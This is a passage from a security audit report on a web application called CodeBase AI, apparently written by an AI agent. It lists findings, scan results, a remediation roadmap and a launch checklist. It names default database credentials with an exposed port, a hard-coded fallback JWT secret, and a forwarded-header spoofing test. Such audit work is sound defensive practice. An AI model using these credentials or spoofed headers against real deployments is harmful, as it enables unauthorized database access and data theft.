11. **Potential Impact**: IP spoofing, rate limiter evasion, audit trail falsification.
12. **Recommended Remediation**:
    - Restrict `--forwarded-allow-ips` to known reverse proxy IPs (e.g., `127.0.0.1` or internal Docker network CIDR), or make it configurable via an environment variable `FORWARDED_ALLOW_IPS` with a safe default.
13. **Verification Test**: Send request with `X-Forwarded-For: 8.8.8.8` through proxy; verify that backend only honors headers from trusted proxy upstream.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `backend/Dockerfile`).

---

#### Finding HIGH-21 (INFRA-05): Insecure Fallback Credentials & Publicly Exposed Database Port in Docker Compose

1. **Finding ID**: `HIGH-21` (Specialist Ref: `INFRA-05`)
2. **Vulnerability Name**: Insecure Fallback Credentials & Publicly Exposed Database Port in Docker Compose
3. **Severity**: **High**
4. **CWE Classification**: CWE-1188 (Insecure Default Initialization), CWE-798 (Use of Hard-coded Credentials)
5. **CVSS v3.1 Score & Vector**: **8.1** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`)
6. **Exact Affected File & Line Numbers**: `docker-compose.yml`: lines 7–11, 26–29
7. **Relevant Code Evidence**:
   ```yaml
   # docker-compose.yml:7-11
   services:
     db:
       image: pgvector/pgvector:pg15
       environment:
         POSTGRES_USER: ${POSTGRES_USER:-postgres}
         POSTGRES_PASSWORD: ${POSTGRES_PASSWORD:-postgres}
         POSTGRES_DB: ${POSTGRES_DB:-codebase_ai}
       ports:
         - "5432:5432"  # [!] Binds database to 0.0.0.0 on the host!
   ```
   ```yaml
   # docker-compose.yml:27
   JWT_SECRET: ${JWT_SECRET:-insecure_dev_jwt_secret_change_in_production_32chars}
   ```
8. **Technical Explanation**:
   `docker-compose.yml` defines default fallback credentials (`postgres:postgres`, `insecure_dev_jwt_secret_change_in_production_32chars`) and maps port `5432:5432` directly to the host machine interface (`0.0.0.0:5432`). If deployed on a cloud virtual machine (e.g. EC2, DigitalOcean droplet) without modifying `.env`, the PostgreSQL database is exposed to the public internet with known default credentials `postgres:postgres`, permitting direct external access.
9. **Root Cause**: Insecure default fallbacks and binding database port to external host interface.
10. **Reproducible Attack Scenario**:
    - Developer launches project on a cloud server using `docker compose up -d`.
    - Automated internet scanner discovers open port 5432.
    - Scanner logs into PostgreSQL using default credentials `postgres:postgres` and steals or drops the entire database.
11. **Potential Impact**: Complete database takeover, data exfiltration, ransomware destruction.
12. **Recommended Remediation**:
    - Remove `ports:` from the `db` service so PostgreSQL is only reachable via the internal Docker network.
    - If local host access is required, bind strictly to localhost: `"127.0.0.1:5432:5432"`.
    - Fail startup if `POSTGRES_PASSWORD` or `JWT_SECRET` are unset or match defaults.
13. **Verification Test**: Inspect `docker-compose.yml` port mappings and ensure 0.0.0.0 is not bound.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `docker-compose.yml`).

---

#### Finding HIGH-22 (INFRA-06): Production Startup Configuration Validation Bypassed in Docker Compose

1. **Finding ID**: `HIGH-22` (Specialist Ref: `INFRA-06`)
2. **Vulnerability Name**: Production Startup Configuration Validation Bypassed in Docker Compose
3. **Severity**: **High**
4. **CWE Classification**: CWE-1188 (Insecure Default Initialization), CWE-670 (Always-Incorrect Control Flow)
5. **CVSS v3.1 Score & Vector**: **7.4** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`)
6. **Exact Affected File & Line Numbers**:
   - `docker-compose.yml`: line 31
   - `backend/app/core/config.py`: lines 101–140
7. **Relevant Code Evidence**:
   ```yaml
   # docker-compose.yml:31
   ENVIRONMENT: ${ENVIRONMENT:-development}  # Defaults to development!
   ```
   ```python
   # backend/app/core/config.py:101-105
   def validate_production_configuration():
       is_prod = settings.ENVIRONMENT.lower() in ("production", "prod")
       if not is_prod:
           return  # [!] Entire validation check is skipped!
   ```
8. **Technical Explanation**:
   The validation routine `validate_production_configuration()` verifies secrets, encryption keys, CORS origins, and database URLs. However, the routine immediately returns if `ENVIRONMENT` is not `"production"` or `"prod"`. In `docker-compose.yml`, `ENVIRONMENT` defaults to `development`. As a result, when running under Docker Compose, all security validation checks are skipped, allowing insecure fallback secrets and development CORS settings to persist silently.
9. **Root Cause**: Permitting production-like container deployments to run in unvalidated development mode by default.
10. **Reproducible Attack Scenario**:
    - Operator deploys containers using Docker Compose without explicitly configuring `ENVIRONMENT=production`.
    - The backend runs with insecure JWT secrets and disabled validations without raising any startup warnings or errors.
11. **Potential Impact**: Silent deployment of insecure configurations without operator awareness.
12. **Recommended Remediation**:
    - In `backend/Dockerfile`, set `ENV ENVIRONMENT=production`.
    - In `docker-compose.yml`, require explicit environment variables without insecure fallbacks.
13. **Verification Test**: Start container without setting `JWT_SECRET`; verify that startup immediately terminates with a validation error.
14. **Confidence Level & Verification Status**: **Confirmed** (Verified in `docker-compose.yml` and `backend/app/core/config.py`).

---

## Section E: Medium, Low & Informational Findings Overview

Below is the consolidated register of all independently verified **Medium**, **Low**, and **Informational** findings, with references to their corresponding specialist reports.

### E.1 Medium Severity Findings (22 Findings)

| ID | Title & Vulnerability Summary | Affected File(s) | Specialist Report |
| :--- | :--- | :--- | :--- |
| **MED-01** | **AUTH-02**: Observable timing & response differences enabling user enumeration | `backend/app/api/routers/auth.py:40-70` | [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md#L30) |
| **MED-02** | **AUTH-04**: Ineffective session invalidation on logout & lack of JWT revocation | `backend/app/api/routers/auth.py:200-215` | [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md#L32) |
| **MED-03** | **AUTH-05**: Mutable subject identifier (`email`) & missing JWT standard security claims | `backend/app/auth/security.py:28-45` | [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md#L33) |
| **MED-04** | **AUTH-06**: Missing password complexity constraints & Bcrypt 72-byte truncation risk | `backend/app/schemas/user.py:10-18` | [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md#L34) |
| **MED-05** | **AUTH-07**: Dual-channel cookie authentication lacking CSRF protection for state changes | `backend/app/api/dependencies.py:35-50` | [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md#L35) |
| **MED-06** | **AUTH-09**: GitHub OAuth callback overwrites scoped repository PATs with email token | `backend/app/api/routers/auth.py:175-178` | [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md#L37) |
| **MED-07** | **BACKEND-03**: Cross-tenant source code probing via global embedding reuse query | `backend/app/services/gemini_service.py:590-610` | [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md#L56) |
| **MED-08** | **BACKEND-05**: Denial of Service via monolithic in-memory repository accumulation | `backend/app/services/repository_service.py:140-190` | [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md#L58) |
| **MED-09** | **BACKEND-07**: Unbounded streaming download in GitHub repository ingestion | `backend/app/services/github_service.py:520-560` | [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md#L60) |
| **MED-10** | **BACKEND-09**: Direct & indirect prompt injection via raw context interpolation | `backend/app/services/gemini_service.py:280-320` | [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md#L62) |
| **MED-11** | **BACKEND-11**: Monolithic subprocess stdin overload & V8 heap crash in AST parser | `backend/app/services/change_set_service.py:280` | [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md#L64) |
| **MED-12** | **DB-09**: Transactional DDL wrapper in `env.py` preventing concurrent indexing | `backend/alembic/env.py:80-95` | [03-database-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/03-database-audit.md#L68) |
| **MED-13** | **DB-10**: Monetary drift and floating-point inaccuracy in token & cost ledger | `backend/app/models/budget.py:78-85` | [03-database-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/03-database-audit.md#L69) |
| **MED-14** | **DB-11**: Missing composite unique constraints permitting resource duplication | `backend/app/models/repository.py:18` | [03-database-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/03-database-audit.md#L70) |
| **MED-15** | **FRONT-04**: Missing server-side route guards in Next.js (layout leakage & FOUC) | `app/dashboard/page.tsx:25-35` | [04-frontend-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/04-frontend-audit.md#L28) |
| **MED-16** | **FRONT-05**: Missing anti-CSRF mitigations for API calls sent with credentials | `lib/api.ts:30-45` | [04-frontend-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/04-frontend-audit.md#L29) |
| **MED-17** | **FRONT-06**: GitHub PAT retained in client state despite server-side claim | `components/repository/PullRequestsModal.tsx:45` | [04-frontend-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/04-frontend-audit.md#L30) |
| **MED-18** | **FRONT-07**: Bypassed API error wrapper in SSE chat causing unhandled 401 desync | `app/repository/[id]/page.tsx:420-450` | [04-frontend-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/04-frontend-audit.md#L31) |
| **MED-19** | **INFRA-07**: `backend/app/main.py` automatically copies `.env.example` to `.env` | `backend/app/main.py:12-14` | [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md#L38) |
| **MED-20** | **INFRA-08**: Complete absence of standard HTTP security headers (CSP, HSTS) | `backend/app/main.py:110-120` | [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md#L39) |
| **MED-21** | **INFRA-09**: Unpinned Python requirements & obsolete libraries (`python-jose`) | `backend/requirements.txt:1-15` | [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md#L40) |
| **MED-22** | **INFRA-14**: CI/CD pipeline lacks automated vulnerability and container scanning | `.github/workflows/secret-scanning.yml` | [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md#L45) |

---

### E.2 Low & Informational Severity Findings (16 Findings)

- **AUTH-10 (Low)**: Incomplete credential redaction regex omitting GitHub User OAuth tokens (`ghu_`). [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md#L38)
- **AUTH-11 (Low)**: Unbounded memory consumption and race conditions during bulk credential migration. [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md#L39)
- **AUTH-12 (Info)**: Non-functional OAuth test harness script (`backend/test_oauth.py`) committed to backend root. [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md#L40)
- **BACKEND-10 (Low)**: Missing idempotency key in streaming chat dispatches leading to duplicate reservations. [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md#L63)
- **BACKEND-12 (Low)**: Unbounded payload string length in `AskRequest.question` causing premature DB writes. [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md#L65)
- **BACKEND-13 (Low)**: Unbounded search string length and unescaped SQL wildcards in global search. [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md#L66)
- **BACKEND-14 (Low)**: Unpaginated bulk data retrieval endpoints for chunks and files risking memory spikes. [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md#L67)
- **DB-12 (Low)**: Alembic configuration omits column type and default comparison, risking silent schema drift. [03-database-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/03-database-audit.md#L71)
- **DB-13 (Low)**: Destructive and asymmetric downgrade migrations risking unrecoverable data loss. [03-database-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/03-database-audit.md#L72)
- **FRONT-08 (Low)**: Client-side DOM node exhaustion in Prism syntax highlighter during large file views. [04-frontend-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/04-frontend-audit.md#L32)
- **FRONT-09 (Info)**: Duplicate global keydown listeners for `⌘K` command palette in `GlobalSearch` and `SearchModal`. [04-frontend-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/04-frontend-audit.md#L33)
- **INFRA-10 (Low)**: Mutable Docker base image tags (`python:3.10-slim`) without cryptographic digest pinning. [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md#L41)
- **INFRA-11 (Low)**: Production container installs `curl` solely for health checks and grants broad codebase write access. [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md#L42)
- **INFRA-12 (Low)**: Missing CPU and memory resource limits in `docker-compose.yml`. [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md#L43)
- **INFRA-13 (Info)**: Semantic healthcheck mismatch between Dockerfile (`/health`, shallow) and Compose (`/ready`, deep). [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md#L44)
- **INFRA-15 (High)**: Transitive build dependencies suffer from high-severity CVEs (`postcss`, `sharp`, DoS). [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md#L46)

---

## Section F: Specialist Agent Reports

Detailed technical evidence, code traces, and individual remediation diffs are documented in the standalone specialist audit reports:

- **Automated Scans**: [00-automated-scans.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/00-automated-scans.md)
- **Agent 1 (Authentication & Authorization)**: [01-auth-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/01-auth-audit.md)
- **Agent 2 (Backend & Business Logic)**: [02-backend-api-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/02-backend-api-audit.md)
- **Agent 3 (Database & Storage Architecture)**: [03-database-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/03-database-audit.md)
- **Agent 4 (Frontend & Client Security)**: [04-frontend-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/04-frontend-audit.md)
- **Agent 5 (Infrastructure & Deployment)**: [05-infra-deps-audit.md](file:///Users/omgangwar/Documents/Projects/CodeBase%20AI/security-audit/05-infra-deps-audit.md)

---

## Section G: Automated Security Testing Results

### G.1 Execution Summary
- **npm audit**: Executed against frontend root dependencies (520 total dependencies scanned).
  - Exit code: `1` (Vulnerabilities found).
  - Findings: **25 vulnerabilities** (2 Critical, 7 High, 16 Moderate).
  - Primary Drivers: `next@15.3.3` (multiple critical CVEs in image optimization, SSRF, middleware bypass), `dompurify` via `html2pdf.js` (client-side XSS), `postcss` (path traversal in sourcemaps), `sharp` (libvips memory corruption).
- **Gitleaks (v8.30.1)**: Executed across all 58 repository commits with `--redact` enabled.
  - Exit code: `0` (Clean).
  - Active Leaks: `0`. Historical non-functional test keys safely recorded in `.gitleaksignore`.
- **Custom Pre-Commit Scanner (`scripts/secret_scan.py`)**: Checked all tracked repository files for forbidden extensions and credentials.
  - Exit code: `0` (Clean).
- **Scanner Limitations**: Python dependency scanners (`pip-audit`, `safety`) and SAST tools (`semgrep`, `bandit`) were not installed in the local environment and could not be run without installing external packages.

---

## Section H: Business Impact Assessment

| Risk Category | Potential Business & Operational Consequences | Severity |
| :--- | :--- | :--- |
| **Financial & Billing** | Arbitrary tampering with the usage ledger (`CRIT-01`) combined with universal bypass of the per-user $2.00 spending cap (`HIGH-07`) allows malicious or runaway clients to incur thousands of dollars in Google Gemini billing charges, directly draining operational budgets. | **Critical** |
| **Account & Identity** | The insecure OAuth account linking flaw (`HIGH-01`) allows malicious actors to execute account takeover against corporate accounts, accessing customer repositories and session history. | **High** |
| **Customer Data & IP** | The total absence of PostgreSQL RLS (`CRIT-02`) combined with plaintext source code storage (`HIGH-13`) and insecure `.env` ingestion (`HIGH-06`) exposes proprietary intellectual property, trade secrets, and API keys across customer organizations. | **Critical** |
| **Infrastructure & Uptime** | Unauthenticated RCE in `next@15.3.3` (`CRIT-03`), ZIP bombs (`HIGH-05`), missing foreign key indexes (`HIGH-10`), and missing rate limits on bcrypt routes (`HIGH-02`) create multiple independent vectors for complete platform denial of service. | **High** |
| **Legal & Regulatory** | Co-mingling multi-tenant customer code without database-level access controls or TLS enforcement violates SOC 2 Type II, ISO 27001, and GDPR Article 32 requirements, exposing the company to regulatory fines and liability. | **High** |

---

## Section I: Prioritised Remediation Roadmap

Remediation must be executed strictly in phased order. **No code or configuration changes should be applied until this master report is reviewed and approved.**

```
[ P0: Immediate Blockers ] ──► [ P1: Pre-Production ] ──► [ P2: Next Sprint ] ──► [ P3: Hardening ]
  - Fix Ledger Auth              - Fix OAuth Takeover        - Next.js Middleware     - TDE Encryption
  - Pass user_id to AI           - Fix XSS & localStorage    - DB Pool Timeouts       - HNSW Vector Index
  - Upgrade Next.js >=15.5       - Remove venv from Git      - Password Strength      - CI/CD Scanners
```

### Phase P0: Immediate Critical Action (Production Blockers)
1. **Restrict Budget Reconciliation (`CRIT-01`)**: Add `admin_required` dependency on `POST /budget/reconcile/{reservation_id}` and enforce tenancy filters in `budget_service.py`.
2. **Enforce Mandatory `user_id` Attribution in AI Calls (`HIGH-07`)**: Refactor `gemini_service` and `BudgetService.reserve_budget` to require `user_id: uuid.UUID` as a non-null argument across all routers and services.
3. **Upgrade Next.js (`CRIT-03`)**: Upgrade `package.json` to `"next": ">=15.5.29"` to patch multiple unauthenticated RCE and SSRF advisories.

### Phase P1: Must Fix Before Accepting Real Customers
1. **Remediate Account Linking in OAuth (`HIGH-01`)**: Require email confirmation or existing password re-authentication before linking GitHub accounts to pre-existing email records in `backend/app/api/routers/auth.py`.
2. **Eliminate Stored & DOM XSS (`HIGH-15`, `HIGH-16`)**:
   - Replace `dangerouslySetInnerHTML` in `app/repository/[id]/page.tsx` with a sanitized markdown renderer.
   - Escape HTML content in `components/repository/ChatMessage.tsx` before invoking `html2pdf.js`.
3. **Migrate JWT Storage from `localStorage` to `HttpOnly` Cookies (`HIGH-17`)**: Configure backend authentication routes to set `HttpOnly`, `Secure`, `SameSite=Lax` cookies; remove `localStorage.setItem("token")`.
4. **Purge Virtualenv Binaries from Git (`HIGH-18`)**: Run `git rm -r --cached backend/venv/`, add to `.gitignore`, and update `.githooks/pre-commit`.
5. **Secure Docker Compose & Container Configurations (`HIGH-20`, `HIGH-21`, `HIGH-22`)**:
   - Remove `5432:5432` external host port binding in `docker-compose.yml`.
   - Remove wildcard `--forwarded-allow-ips=*` in `backend/Dockerfile`.
   - Require explicit strong passwords in environment variables.
6. **Harden File & Archive Ingestion (`HIGH-05`, `HIGH-06`)**:
   - Add streaming size limits to ZIP decompression to prevent decompression bombs.
   - Exclude `.env*`, `.pem`, and credential files from ingestion in `repository_service.py`.
7. **Fix Gitleaks Allowlist (`HIGH-19`)**: Remove `^\.env$` from `.gitleaks.toml` allowlist.

### Phase P2: Next Development Cycle
1. **Database Multi-Tenancy & Indexing (`CRIT-02`, `HIGH-10`, `HIGH-11`)**:
   - Implement PostgreSQL Row-Level Security (RLS) policies across all multi-tenant tables.
   - Add missing indexes on child foreign key columns (`chunks.repository_id`, `files.repository_id`).
   - Create an HNSW index on `chunks.embedding`.
2. **Preserve Financial Audit Records (`HIGH-12`)**: Change `ApiUsageLedger.repository_id` constraint from `ON DELETE CASCADE` to `ON DELETE SET NULL`.
3. **Implement Rate Limiting on Auth Routes (`HIGH-02`)**: Add Redis-backed throttling (`slowapi`) on `/auth/login` and `/auth/register`.
4. **Enforce Database TLS & Statement Timeouts (`HIGH-08`, `HIGH-09`)**: Add `sslmode=require` and 15-second statement timeouts to `asyncpg` engine configuration.
5. **Add Server-Side Route Protection (`MED-15`)**: Add Next.js `middleware.ts` to enforce authentication before rendering private dashboard pages.

### Phase P3: Planned Security Hardening
1. **Implement HTTP Security Headers (`MED-20`)**: Add middleware enforcing CSP, HSTS, `X-Frame-Options: DENY`, and `X-Content-Type-Options: nosniff`.
2. **Cryptographic Key Separation (`HIGH-03`)**: Replace Fernet derivation with AES-256-GCM and enforce random derivation salts.
3. **Automated CI/CD Vulnerability Gates (`MED-22`)**: Add `npm audit` and `pip-audit` to GitHub Actions workflow.

---

## Section J: Production Launch Security Checklist

Prior to launching CodeBase AI to public customers, the engineering team must satisfy and sign off on each item in this checklist:

- [ ] **Financial Controls Verified**:
  - [ ] `POST /budget/reconcile/{reservation_id}` returns 403 Forbidden for non-superusers.
  - [ ] AI requests without `user_id` are rejected by the budget service.
  - [ ] Per-user daily cap ($2.00) successfully blocks excess usage in live tests.
  - [ ] Deleting a repository preserves historical `api_usage_ledger` rows.
- [ ] **Authentication & Session Security**:
  - [ ] Pre-registration account linking vulnerability in GitHub OAuth is resolved.
  - [ ] JWT tokens are transmitted via `HttpOnly`, `Secure` cookies; `localStorage` contains no tokens.
  - [ ] Rate limiting is enforced on `/auth/login` and `/auth/register` (max 5 attempts/minute).
  - [ ] Passwords enforce minimum 10-character length and complexity.
- [ ] **Client-Side Security**:
  - [ ] All occurrences of `dangerouslySetInnerHTML` are removed or sanitized via `DOMPurify`.
  - [ ] Chat PDF export does not evaluate arbitrary HTML in the active DOM.
  - [ ] Standard HTTP security headers (CSP, HSTS, X-Content-Type-Options) are configured.
- [ ] **Data & Multi-Tenancy Protection**:
  - [ ] PostgreSQL Row-Level Security (RLS) is enabled and tested across tenant boundaries.
  - [ ] PostgreSQL connections enforce TLS encryption (`sslmode=require`).
  - [ ] Vector similarity search uses an HNSW index; sequential table scans are eliminated.
  - [ ] `.env` and credential files are strictly blocked from file uploads and ingestion.
- [ ] **Supply Chain & Infrastructure**:
  - [ ] Next.js is upgraded to `>=15.5.29`; `npm audit` reports 0 Critical or High vulnerabilities.
  - [ ] `backend/venv` is completely removed from Git version control.
  - [ ] `.gitleaks.toml` does not allowlist `.env` files.
  - [ ] Docker Compose does not expose port 5432 to `0.0.0.0`.
  - [ ] Uvicorn does not trust forwarded headers from arbitrary client IPs.

---

## Section K: Remaining Risks & Audit Limitations

1. **Components Not Inspected**:
   - External Google Gemini API cloud infrastructure and internal model weights.
   - GitHub OAuth provider servers and third-party webhook delivery networks.
   - Hosted production DNS, Cloudflare/WAF configurations, and physical host hypervisors.
2. **Tests Not Executed**:
   - Active dynamic application security testing (DAST) or automated penetration testing tools (e.g. OWASP ZAP) were intentionally excluded per the read-only mandate.
   - High-volume stress testing against the live PostgreSQL database was not executed.
3. **Assumptions Made**:
   - It is assumed that production deployments will use a managed PostgreSQL instance (e.g. AWS RDS or GCP Cloud SQL) rather than running the development `docker-compose.yml` directly in production.
   - It is assumed that secret keys in live production environments will be injected via secret managers (e.g. HashiCorp Vault, AWS Secrets Manager) rather than unencrypted disk files.

---

**Report Prepared By**: Google DeepMind Antigravity Advanced Agentic Coding Pair  
**Status**: Consolidated Master Report Completed. Ready for User Review.
